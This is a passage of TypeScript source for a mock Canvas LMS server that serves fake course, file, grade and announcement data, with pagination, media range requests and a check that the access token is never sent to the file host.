    103: [folder(500, 'course files', null)]
  }
  const files: Record<number, ReturnType<typeof file>[]> = {
    102: [
      file(555, 300, 'Syllabus.pdf', 182_000, 'pdf', -60),
      file(556, 300, 'Periodic table.png', 640_000, 'image', -60),
      file(557, 302, 'Lecture 1.pptx', 4_200_000, 'ppt', -50),
      file(558, 303, 'Lecture 10.pptx', 5_600_000, 'ppt', -2),
      file(559, 304, 'Lab 1 handout.pdf', 210_000, 'pdf', -40),
      file(560, 304, 'Lab 1 data.csv', 3_200, 'text', -1, {
        locked_for_user: true,
        url: '',
        lock_info: { asset_string: 'attachment_560', unlock_at: at(now, 1, 8) }
      }),
      file(561, 305, 'Exam 1 answers.pdf', 90_000, 'pdf', -5)
    ]
  }

  return { modules, moduleItems, pages, folders, files }
}

function send(res: ServerResponse, status: number, body: unknown, headers: Record<string, string> = {}) {
  res.writeHead(status, { 'Content-Type': 'application/json', ...headers })
  res.end(JSON.stringify(body))
}

/** Serves a list in pages of `pageSize`, with a Canvas-style Link header. */
function paginate(req: IncomingMessage, res: ServerResponse, origin: string, items: unknown[], pageSize: number) {
  const url = new URL(req.url ?? '/', origin)
  const page = Number(url.searchParams.get('page') ?? '1')
  const slice = items.slice((page - 1) * pageSize, page * pageSize)
  const links: string[] = []
  if (page * pageSize < items.length) {
    const next = new URL(url)
    next.searchParams.set('page', String(page + 1))
    links.push(`<${next}>; rel="next"`)
  }
  send(res, 200, slice, links.length ? { Link: links.join(',') } : {})
}

/** Sends a picture or video, or the part of it the request asks for, which Apple's player needs. */
function sendMedia(req: IncomingMessage, res: ServerResponse, name: string) {
  const body = readFileSync(join(__dirname, 'mock-media', name))
  const type = name.endsWith('.png') ? 'image/png' : name.endsWith('.m4a') ? 'audio/mp4' : 'video/mp4'
  const range = req.headers.range?.match(/^bytes=(\d+)-(\d*)$/)
  if (!range) {
    res.writeHead(200, { 'Content-Type': type, 'Content-Length': body.length, 'Accept-Ranges': 'bytes' })
    return res.end(body)
  }
  const start = Number(range[1])
  const end = Math.min(range[2] ? Number(range[2]) : Infinity, body.length - 1)
  res.writeHead(206, {
    'Content-Type': type,
    'Content-Length': end - start + 1,
    'Content-Range': `bytes ${start}-${end}/${body.length}`,
    'Accept-Ranges': 'bytes'
  })
  res.end(body.subarray(start, end + 1))
}

export interface MockOptions {
  /** Whether some courses are starred in Canvas (default true). */
  starred?: boolean
}

export function startMockCanvas(
  port = 4010,
  { starred = true }: MockOptions = {}
): Promise<{ server: Server; baseUrl: string; requests: string[] }> {
  const requests: string[] = []
  let rateLimitedOnce = false

  const server = createServer((req, res) => {
    const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
    // The same server by another name, so to the app it's another site: where Canvas keeps files.
    const files = origin.replace('127.0.0.1', 'localhost')
    const url = new URL(req.url ?? '/', origin)
    if (req.headers.host?.startsWith('localhost')) {
      const leaked = req.headers.authorization ? ' SENT THE TOKEN' : ''
      requests.push(`${req.method} ${files}${url.pathname}${url.search}${leaked}`)
      if (leaked) return send(res, 400, { error: 'The token must never come here.' })
      if (url.pathname === '/files/cell.png' || url.pathname === '/offsite/campus.png') return sendMedia(req, res, 'cell.png')
      if (url.pathname === '/files/clip.mp4') return sendMedia(req, res, 'clip.mp4')
      if (url.pathname === '/files/tone.m4a') return sendMedia(req, res, 'tone.m4a')
      return send(res, 404, { error: 'not found' })
    }
    requests.push(`${req.method} ${url.pathname}${url.search}`)

    // Like Canvas, anyone can ask where a recording's versions are.
    if (url.pathname === '/media_objects/m-demo1/info') {
      return send(res, 200, {
        media_id: 'm-demo1',
        media_sources: [
          { content_type: 'video/webm', bitrate: '900000', url: `${files}/files/clip.webm` },
          { content_type: 'video/mp4', bitrate: '500000', url: `${files}/files/clip.mp4?recording=1` }
        ]
      })
    }
    // Canvas only takes the token under /api/. Everywhere else it sends you to sign in.
    if (!url.pathname.startsWith('/api/')) {
      res.writeHead(200, { 'Content-Type': 'text/html' })
      return res.end('<!doctype html><title>Log in to Canvas</title>')
    }

    if (req.headers.authorization !== `Bearer ${MOCK_TOKEN}`) {
      // Canvas sends this header only for a bad token, not for pages you aren't allowed to see.
      return send(res, 401, { errors: [{ message: 'Invalid access token.' }] }, { 'WWW-Authenticate': 'Bearer realm="canvas-lms"' })
    }

    const now = new Date()
    const data = fixtures(now, files)
    const path = url.pathname

    const fileMatch = path.match(/^\/api\/v1\/files\/(\d+)\/public_url$/)
    if (fileMatch) {
      const name = { 9: 'cell.png', 10: 'clip.mp4', 11: 'tone.m4a', 701: 'cell.png' }[fileMatch[1]]
      return name
        ? send(res, 200, { public_url: `${files}/files/${name}?signature=${fileMatch[1]}` })
        : send(res, 404, { errors: [{ message: 'The specified resource does not exist.' }] })
    }

    // Like Canvas, these fields only come back when the request asks for them.
    const presentCourse = (c: (typeof data.courses)[number], includes: string[]) => {
      const grades = gradeData(c.id)
      return {
        ...c,
        ...(includes.includes('favorites') && { is_favorite: starred && STARRED.has(c.id) }),
        ...(includes.includes('grading_scheme') &&
          grades && {
            // Canvas sends its default scheme for courses that don't use one.
            grading_scheme:
              mockGrades.grading_schemes[(grades.grading_scheme ?? 'canvas_default') as keyof typeof mockGrades.grading_schemes],
            points_based_grading_scheme: false
          }),
        ...(includes.includes('current_grading_period_scores') &&
          grades && { has_grading_periods: false, has_weighted_grading_periods: false })
      }
    }

    if (path === '/api/v1/users/self') return send(res, 200, { id: 1, name: 'Sample Student', short_name: 'Sam' })
    if (path === '/api/v1/users/self/colors') return send(res, 200, data.colors)
    // Pages of 2 regardless of per_page, so pagination always gets exercised.
    if (path === '/api/v1/courses') {
      const includes = url.searchParams.getAll('include[]')
      return paginate(req, res, origin, data.courses.map((c) => presentCourse(c, includes)), 2)
    }

    const courseMatch = path.match(/^\/api\/v1\/courses\/(\d+)$/)
    if (courseMatch) {
      const course = data.courses.find((c) => c.id === Number(courseMatch[1]))
      if (!course || 'access_restricted_by_date' in course) return send(res, 404, { errors: [{ message: 'not found' }] })
      return send(res, 200, presentCourse(course, url.searchParams.getAll('include[]')))
    }

    const groupMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/assignment_groups$/)
    if (groupMatch) {
      const id = Number(groupMatch[1])
      if (id === 102 && !rateLimitedOnce) {
        rateLimitedOnce = true
        res.writeHead(403, { 'Content-Type': 'text/plain' })
        return res.end('403 Forbidden (Rate Limit Exceeded)')
      }
      if (!gradeData(id)) return send(res, 404, { errors: [{ message: 'not found' }] })
      // Assignments, and the student's submission for each, only when the request asks for them.
      const includes = url.searchParams.getAll('include[]')
      const present = assignmentPresenter(id, data, now, origin, includes)
      const groups = groupsOf(id).map(({ assignments, ...group }) =>
        includes.includes('assignments') ? { ...group, assignments: assignments.map((a) => present(a, group.id)) } : group
      )
      return send(res, 200, groups)
    }

    // One assignment, with its instructions and rubric, or the student's own submission for it.
    const assignmentMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/assignments\/(\d+)(\/submissions\/self)?$/)
    if (assignmentMatch) {
      const courseId = Number(assignmentMatch[1])
      const id = Number(assignmentMatch[2])
      const group = groupsOf(courseId).find((g) => g.assignments.some((a) => a.id === id))
      const assignment = group?.assignments.find((a) => a.id === id)
      if (!group || !assignment) return send(res, 404, { errors: [{ message: 'The specified resource does not exist.' }] })
      const includes = url.searchParams.getAll('include[]')
      const rubric = RUBRICS[id]

      if (assignmentMatch[3]) {
        const { submission } = assignmentPresenter(courseId, data, now, origin, ['submission'])(assignment, group.id)
        if (!submission) return send(res, 404, { errors: [{ message: 'The specified resource does not exist.' }] })
        return send(res, 200, {
          id: id * 10,
          assignment_id: id,
          ...submission,
          ...(includes.includes('rubric_assessment') && submission.posted_at && rubric?.marks && { rubric_assessment: rubric.marks }),
          ...(includes.includes('submission_comments') && {
            submission_comments: (COMMENTS[id] ?? []).map(({ daysAgo, ...comment }) => ({ ...comment, created_at: at(now, -daysAgo, 14) }))
          })
        })
      }

      return send(res, 200, {
        ...assignmentPresenter(courseId, data, now, origin, includes)(assignment, group.id),
        description: DESCRIPTIONS[id] ?? `<p>Instructions for ${assignment.name}. Ask in the course discussion if anything's unclear.</p>`,
        ...(rubric && {
          rubric: rubric.criteria,
          rubric_settings: {
            title: rubric.title,
            points_possible: rubric.criteria.reduce((sum, row) => sum + row.points, 0),
            hide_score_total: false,
            hide_points: false
          }
        })
      })
    }

    const tabsMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/tabs$/)
    if (tabsMatch) {
      const tabs = data.tabs[Number(tabsMatch[1])]
      return tabs ? paginate(req, res, origin, tabs, 4) : send(res, 404, { errors: [{ message: 'not found' }] })
    }

    const content = courseContent(now)
    const contentMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/(modules|pages|folders|files)(?:\/([^/]+))?(\/items)?$/)
    if (contentMatch) {
      const [, id, kind, key, items] = contentMatch
      const courseId = Number(id)
      if (!data.courses.some((c) => c.id === courseId)) return send(res, 404, { errors: [{ message: 'not found' }] })
      // Like Canvas: the list of pages is gone when Pages is off, and files are refused when Files
      // is off; folders, modules and each page still answer.
      const off = (tabId: string) =>
        !(data.tabs[courseId] as { id: string; hidden?: boolean }[] | undefined)?.some((t) => t.id === tabId && !t.hidden)
      if (kind === 'modules' && !key) return paginate(req, res, origin, content.modules[courseId] ?? [], 3)
      if (kind === 'modules' && items) return paginate(req, res, origin, content.moduleItems[Number(key)] ?? [], 2)
      if (kind === 'pages' && !key) {
        if (off('pages')) return send(res, 404, { message: 'That page has been disabled for this course' })
        return paginate(req, res, origin, (content.pages[courseId] ?? []).map(({ body: _body, ...page }) => page), 4)
      }
      if (kind === 'pages' && key) {
        const page = (content.pages[courseId] ?? []).find((p) => p.url === decodeURIComponent(key))
        if (!page) return send(res, 404, { errors: [{ message: 'page not found' }] })
        const { body, ...rest } = page
        return send(res, 200, page.locked_for_user ? rest : { ...rest, body })
      }
      if (kind === 'folders' && !key) return paginate(req, res, origin, content.folders[courseId] ?? [], 4)
      if (kind === 'files' && !key) {
        if (off('files')) return send(res, 403, { status: 'unauthorized', errors: [{ message: 'user not authorized to perform that action' }] })
        return paginate(req, res, origin, content.files[courseId] ?? [], 4)
      }
    }

    const usersMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/users$/)
    if (usersMatch) {
      const teachers = data.teachers[Number(usersMatch[1])]
      return teachers
        ? paginate(req, res, origin, teachers, 2)
        : send(res, 403, { status: 'unauthorized', errors: [{ message: 'user not authorized to perform that action' }] })
    }

    if (path === '/api/v1/planner/items') {
      const start = Date.parse(url.searchParams.get('start_date') ?? '')
      const end = Date.parse(url.searchParams.get('end_date') ?? '')
      const items = data.planner.filter((i) => {
        const t = Date.parse(i.plannable_date ?? '')
        return (!Number.isFinite(start) || t >= start) && (!Number.isFinite(end) || t <= end)
      })
      return paginate(req, res, origin, items, 100)
    }

    if (path === '/api/v1/users/self/missing_submissions') {
      const items = data.missing.map((m) => ({ ...m, html_url: `${origin}/courses/${m.course_id}/assignments/${m.id}` }))
      return send(res, 200, items)
    }

    if (path === '/api/v1/announcements') {
      const codes = url.searchParams.getAll('context_codes[]')
      const start = Date.parse(url.searchParams.get('start_date') ?? '')
      const items = data.announcements
        .filter((a) => codes.includes(a.context_code))
        .filter((a) => !Number.isFinite(start) || Date.parse(a.posted_at) >= start)
        .filter((a, _, all) => {
          if (url.searchParams.get('latest_only') !== 'true') return true
          const sameCourse = all.filter((other) => other.context_code === a.context_code)
          return sameCourse.every((other) => other.posted_at <= a.posted_at)
        })
        .map((a) => ({
          ...a,
          html_url: `${origin}/courses/${a.context_code.slice(7)}/discussion_topics/${a.id}`,
          read_state: a.id === 8001 ? 'unread' : 'read'
        }))
      return send(res, 200, items)
    }

    send(res, 404, { errors: [{ message: `No mock for ${path}` }] })
  })

  return new Promise((resolve) => {
    server.listen(port, '127.0.0.1', () => {
      const { port: actual } = server.address() as AddressInfo
      resolve({ server, baseUrl: `http://127.0.0.1:${actual}`, requests })
    })
  })
}
